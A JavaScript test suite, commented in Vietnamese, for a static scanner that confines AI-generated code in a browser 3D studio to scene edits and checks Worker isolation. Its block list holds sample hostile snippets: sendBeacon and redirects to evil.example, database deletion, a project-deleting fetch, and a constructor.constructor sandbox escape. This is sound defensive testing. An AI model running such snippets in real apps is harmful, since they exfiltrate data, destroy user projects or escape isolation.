/**
 * Test Copilot Guard — lớp quét tĩnh bảo vệ AI chỉ được thao tác cảnh 3D, không chạm dự án,
 * và xác nhận dead same-realm sandbox (`createSandboxScope` / `compileSandboxed`) đã bị gỡ bỏ.
 *   node tests/test_copilot_guard.mjs
 */
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import * as guardMod from '../js/ai/copilot-guard.js';

const {
  scanGeneratedCode,
  describeViolations,
  stripComments,
  stripStrings
} = guardMod;

let passed = 0;
let failed = 0;
async function test(name, fn) {
  try {
    await fn();
    console.log(`  PASS  ${name}`);
    passed += 1;
  } catch (err) {
    console.error(`  FAIL  ${name}\n        ${err.message}`);
    failed += 1;
  }
}

console.log('\nCopilot Guard suite');

/* ----------------------------- lớp 1: quét tĩnh ---------------------------- */

await test('cho qua code dựng cảnh thông thường', async () => {
  const code = `
    const color = new THREE.Color('#ff0000');
    studio.addCube({ name: 'RedCube', color: '#ff0000' });
    studio.addSphere({ radius: 0.5, position: { x: 1, y: 0.5, z: 0 } });
    const geo = new THREE.BoxGeometry(1, 1, 1);
    const mat = new THREE.MeshStandardMaterial({ color: 0x00ff88, metalness: 0.5 });
    const mesh = new THREE.Mesh(geo, mat);
    mesh.position.set(0, 1, 0);
    scene.add(mesh);
    studio.animate((t) => { mesh.rotation.y = t; });
    window.THREE.Color;
    console.log('done', mesh.name);
  `;
  const verdict = scanGeneratedCode(code);
  assert.equal(verdict.ok, true, JSON.stringify(verdict.violations));
});

const BLOCKED = [
  ['fetch API', `fetch('/api/cloud/projects', { method: 'DELETE' });`],
  ['localStorage', `localStorage.clear();`],
  ['sessionStorage', `sessionStorage.setItem('x', '1');`],
  ['indexedDB', `indexedDB.deleteDatabase('web-blender-studio');`],
  ['cookieStore', `cookieStore.getAll();`],
  ['WebTransport', `new WebTransport('https://evil.example');`],
  ['MessageChannel', `new MessageChannel();`],
  ['document.body', `document.body.innerHTML = '<h1>hacked</h1>';`],
  ['document.cookie', `document.cookie = 'a=1';`],
  ['window.location', `window.location.href = 'https://evil.example';`],
  ['window.open', `window.open('https://evil.example');`],
  ['navigator', `navigator.sendBeacon('https://evil.example', 'x');`],
  ['eval', `eval('1+1');`],
  ['new Function', `const f = new Function('return fetch');`],
  ['import động', `const m = await import('./x.js');`],
  ['constructor.constructor', `({}).constructor.constructor('return fetch')();`],
  ['URL backend trần', `const u = "/api/agent/exec";`],
  ['WebSocket', `const ws = new WebSocket('ws://127.0.0.1:8082');`],
  ['bridge nội bộ', `studioBridge.send({ action: 'eval' });`]
];

for (const [label, code] of BLOCKED) {
  await test(`chặn ${label}`, () => {
    const verdict = scanGeneratedCode(code);
    assert.equal(verdict.ok, false, `lọt: ${code}`);
    assert.ok(verdict.violations.length > 0);
    assert.ok(describeViolations(verdict.violations).length > 0);
  });
}

await test('không chặn nhầm chuỗi/comment có chữ giống lệnh cấm', () => {
  const code = `
    // Không dùng fetch('/api/x') trong cảnh này.
    /* localStorage là của app, AI không đụng. */
    studio.addText({ text: 'fetch(localStorage)' });
  `;
  assert.equal(scanGeneratedCode(code).ok, true);
  assert.ok(stripComments(code).includes('//') === false);
  assert.ok(!stripStrings(`const a = 'localStorage';`).includes('localStorage'));
});

/* ------------------- lớp 2: gỡ bỏ dead same-realm sandbox ------------------ */

await test('dead same-realm sandbox (createSandboxScope / compileSandboxed) đã bị gỡ bỏ', () => {
  assert.equal(guardMod.createSandboxScope, undefined);
  assert.equal(guardMod.compileSandboxed, undefined);
  assert.equal(guardMod.wrapInSandbox, undefined);
});

await test('Worker document/renderer facade không trả object trình duyệt thật', async () => {
  const source = readFileSync(new URL('../js/ai/copilot-exec-worker.js', import.meta.url), 'utf8');
  assert.ok(source.includes('domElement: null'), 'Worker renderer phải không chứa live DOM');
  assert.ok(source.includes('createElement: () => null'), 'Worker document phải không tạo DOM thật');
  assert.ok(!source.includes('ownerDocument'), 'Worker facade không được mở đường ownerDocument');
});

/* ------------------------- lớp 3: tích hợp ai-copilot ----------------------- */

await test('ai-copilot quét tĩnh và chuyển thực thi sang Worker cách ly', async () => {
  const src = readFileSync(new URL('../js/ai/ai-copilot.js', import.meta.url), 'utf8');
  const runtime = readFileSync(new URL('../js/ai/copilot-runtime.js', import.meta.url), 'utf8');
  const worker = readFileSync(new URL('../js/ai/copilot-exec-worker.js', import.meta.url), 'utf8');
  assert.ok(src.includes("from './copilot-guard.js'"), 'thiếu import guard');
  assert.ok(src.includes('scanGeneratedCode(cleanCode)'), 'thiếu quét tĩnh');
  assert.ok(!src.includes("from './copilot-runtime.js'"), 'Worker runtime must stay off the startup path');
  const load = src.indexOf("import('./copilot-runtime.js')");
  assert.ok(load > src.indexOf('scanGeneratedCode(cleanCode)') && load < src.indexOf('new CopilotRuntime('),
    'Copilot must load the Worker runtime after checking the code');
  assert.ok(!src.includes('createSandboxScope('), 'vẫn còn scope same-realm');
  assert.ok(!src.includes('compileSandboxed('), 'vẫn còn compiler same-realm');
  assert.ok(!src.includes('AsyncFunction'), 'vẫn còn AsyncFunction cùng realm');
  assert.ok(runtime.includes("new Worker(new URL('./copilot-exec-worker.js', import.meta.url)"), 'runtime chưa tạo Worker module');
  assert.ok(worker.includes('workerLoaderDocument(initial)'), 'Worker chưa dựng scene mirror từ payload');
});

await test('app.js nạp ShareDialog lazy (không còn import tĩnh)', async () => {
  const src = readFileSync(new URL('../js/app.js', import.meta.url), 'utf8');
  assert.ok(!/^import\s*\{[^}]*ShareDialog[^}]*\}\s*from\s*'\.\/ui\/share-dialog\.js';/m.test(src),
    'ShareDialog vẫn import tĩnh');
  assert.ok(src.includes("await import('./ui/share-dialog.js')"), 'thiếu dynamic import ShareDialog');
  assert.ok(src.includes('_ensureShareDialog('), 'thiếu _ensureShareDialog');
});

console.log(`\nSummary: ${passed} passed, ${failed} failed\n`);
if (failed > 0) process.exit(1);
